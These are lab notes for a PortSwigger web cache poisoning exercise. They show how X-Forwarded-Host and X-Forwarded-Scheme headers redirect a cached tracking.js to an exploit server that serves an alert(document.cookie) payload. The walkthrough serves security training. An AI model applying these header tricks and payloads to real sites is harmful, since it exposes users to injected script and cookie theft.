## Lab: Web cache poisoning with multiple headers
[Link here](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers)

Website contains a vulnerability where it caches a file on the server. Basically a `JS` file that is requested at least twice in less than a minute, it's cached instead of serving it from backend.

### Exploit
File `/resources/js/tracking.js` is cached. Craft an exploit that dispatches another `tracking.js` file from an `attacker.website.com`

### Reconnaissance 
1. In **Proxy** > **HTTP history** find `GET /resources/js/tracking.js` and send it to **Burp Repeater**
2. Add the header `X-Forwarded-Host` and `X-Forwarded-Scheme` to a value other than `https`, like:
   - `X-Forwarded-Host: example.com`
   - `X-Forwarded-Scheme: nothttps`
3. Notice that response is a `302` that tries to fetch `https://example.com/resources/js/tracking.js`

### Attack
1. Go to the exploit server and prepare `GET /resources/js/tracking.js` to serve
```js
alert(document.cookie)
```
![alt text](image.png)
2. From **Burp Repeater** send `GET /resources/js/tracking.js`:
   - `X-Forwarded-Host: exploit-server.net`
   - `X-Forwarded-Scheme: nothttps`
3. Follow redirect
![alt text](image-1.png)
4. Refresh the page from the website and observe that `tracking.js` was cached and serves it with `alert(document.cookie)`